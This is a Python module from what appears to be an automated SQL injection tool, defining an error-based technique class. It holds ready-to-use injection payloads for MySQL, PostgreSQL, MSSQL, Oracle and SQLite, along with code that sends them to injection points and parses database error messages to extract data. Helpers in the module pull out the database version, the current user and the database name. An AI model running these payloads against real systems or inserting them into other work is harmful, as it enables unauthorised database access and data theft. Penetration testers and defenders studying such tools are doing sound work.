"""Error-based SQL injection technique."""

from typing import Dict, List, Optional, Generator
import re
from .base import BaseTechnique, TechniqueResult
from ..core.injector import InjectionPoint


class ErrorBased(BaseTechnique):
    """Error-based SQL injection detection and exploitation."""

    name = "Error-based"
    risk_level = 1

    # Basic error-triggering payloads
    BASIC_PAYLOADS = [
        "'",
        "''",
        '"',
        '`',
        "' OR '1",
        "' AND '1",
        "1'1",
        "\\",
        "'--",
        "'#",
        "' /*",
        "') OR ('1'='1",
    ]

    # Advanced error-based extraction payloads
    EXTRACTION_PAYLOADS = {
        'mysql': [
            # EXTRACTVALUE
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,({query}),0x7e))-- -",
            # UPDATEXML
            "' AND UPDATEXML(1,CONCAT(0x7e,({query}),0x7e),1)-- -",
            # Double query (floor)
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(({query}),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            # EXP overflow (MySQL 5.5.5+)
            "' AND EXP(~(SELECT * FROM (SELECT ({query}))a))-- -",
            # BIGINT overflow
            "' AND (SELECT 1 FROM (SELECT ~0^(SELECT ({query})))x)-- -",
            # NAME_CONST (older MySQL)
            "' AND (SELECT * FROM (SELECT NAME_CONST(({query}),1),NAME_CONST(({query}),1))x)-- -",
        ],
        'postgresql': [
            # CAST error
            "' AND 1=CAST(({query}) AS int)-- -",
            # XML error
            "' AND 1=CAST((SELECT xmlelement(name sqli,({query}))) AS text)-- -",
            # GENERATE_SERIES
            "'; SELECT generate_series(1,1) WHERE 1=CAST(({query}) AS int)-- -",
        ],
        'mssql': [
            # CONVERT error
            "' AND 1=CONVERT(int,({query}))-- -",
            # CAST error
            "' AND 1=CAST(({query}) AS int)-- -",
            # STR concatenation
            "' AND 1=STR(({query}))-- -",
        ],
        'oracle': [
            # CTXSYS.DRITHSX.SN
            "' AND 1=CTXSYS.DRITHSX.SN(1,({query}))-- -",
            # XMLType
            "' AND (SELECT UPPER(XMLType(CHR(60)||CHR(58)||({query})||CHR(62))) FROM dual)='X'-- -",
            # UTL_INADDR
            "' AND 1=UTL_INADDR.GET_HOST_NAME(({query}))-- -",
        ],
        'sqlite': [
            # No true error-based in SQLite, but these can help
            "' AND 1=GLOB('*',({query}))-- -",
        ],
    }

    def get_payloads(self) -> Generator[str, None, None]:
        """Generate error-triggering payloads."""
        for payload in self.BASIC_PAYLOADS:
            yield payload

    def get_extraction_payloads(self, query: str, dbms: str = None) -> List[str]:
        """Get extraction payloads for a specific query."""
        dbms = dbms or self.target_dbms or 'mysql'
        templates = self.EXTRACTION_PAYLOADS.get(dbms, self.EXTRACTION_PAYLOADS['mysql'])
        return [t.format(query=query) for t in templates]

    def test(self, point: InjectionPoint) -> Optional[TechniqueResult]:
        """Test for error-based injection."""
        for payload in self.get_payloads():
            # Try with different closures
            for prefix, suffix in self.get_closures():
                full_payload = self.wrap_payload(payload, prefix, suffix)
                result = self._test_payload(point, full_payload)
                if result:
                    return result

        return None

    def _test_payload(self, point: InjectionPoint, payload: str) -> Optional[TechniqueResult]:
        """Test a single payload."""
        resp, _ = self.make_request(point, payload)

        if resp is None:
            return None

        has_error, dbms = self.response_analyzer.detect_sql_error(resp.text)

        if has_error:
            return TechniqueResult(
                vulnerable=True,
                payload=payload,
                confidence=1.0,  # High confidence for error-based
                dbms=dbms,
                details={
                    'error_type': dbms,
                    'response_code': resp.status_code,
                }
            )

        return None

    def extract_data(self, point: InjectionPoint, query: str,
                     dbms: str = None) -> Optional[str]:
        """Extract data using error-based technique."""
        payloads = self.get_extraction_payloads(query, dbms)

        for payload in payloads:
            resp, _ = self.make_request(point, payload)

            if resp:
                extracted = self._extract_from_error(resp.text)
                if extracted:
                    return extracted

        return None

    def _extract_from_error(self, content: str) -> Optional[str]:
        """Extract data from error message."""
        # Common patterns for extracted data
        patterns = [
            # EXTRACTVALUE/UPDATEXML pattern (MySQL)
            r"XPATH syntax error:\s*'~([^~]+)~'",
            r"XPATH syntax error:\s*'([^']+)'",

            # Double query pattern
            r"Duplicate entry '([^']+)' for key",

            # CAST/CONVERT pattern
            r"Conversion failed when converting.*?'([^']+)'",
            r"invalid input syntax for.*?:\s*\"([^\"]+)\"",

            # Generic patterns
            r"ERROR:.*?:\s*([^\n]+)",
            r"Warning:.*?:\s*([^\n]+)",
        ]

        for pattern in patterns:
            match = re.search(pattern, content, re.IGNORECASE)
            if match:
                return match.group(1).strip()

        return None

    def get_version(self, point: InjectionPoint, dbms: str = None) -> Optional[str]:
        """Get database version using error-based extraction."""
        dbms = dbms or self.target_dbms or 'mysql'

        version_queries = {
            'mysql': 'SELECT VERSION()',
            'postgresql': 'SELECT version()',
            'mssql': 'SELECT @@version',
            'oracle': 'SELECT banner FROM v$version WHERE ROWNUM=1',
            'sqlite': 'SELECT sqlite_version()',
        }

        query = version_queries.get(dbms, version_queries['mysql'])
        return self.extract_data(point, query, dbms)

    def get_current_user(self, point: InjectionPoint, dbms: str = None) -> Optional[str]:
        """Get current database user using error-based extraction."""
        dbms = dbms or self.target_dbms or 'mysql'

        user_queries = {
            'mysql': 'SELECT user()',
            'postgresql': 'SELECT current_user',
            'mssql': 'SELECT SYSTEM_USER',
            'oracle': 'SELECT USER FROM dual',
            'sqlite': 'SELECT "sqlite_user"',
        }

        query = user_queries.get(dbms, user_queries['mysql'])
        return self.extract_data(point, query, dbms)

    def get_current_database(self, point: InjectionPoint, dbms: str = None) -> Optional[str]:
        """Get current database name using error-based extraction."""
        dbms = dbms or self.target_dbms or 'mysql'

        db_queries = {
            'mysql': 'SELECT database()',
            'postgresql': 'SELECT current_database()',
            'mssql': 'SELECT DB_NAME()',
            'oracle': 'SELECT ora_database_name FROM dual',
            'sqlite': 'SELECT "main"',
        }

        query = db_queries.get(dbms, db_queries['mysql'])
        return self.extract_data(point, query, dbms)
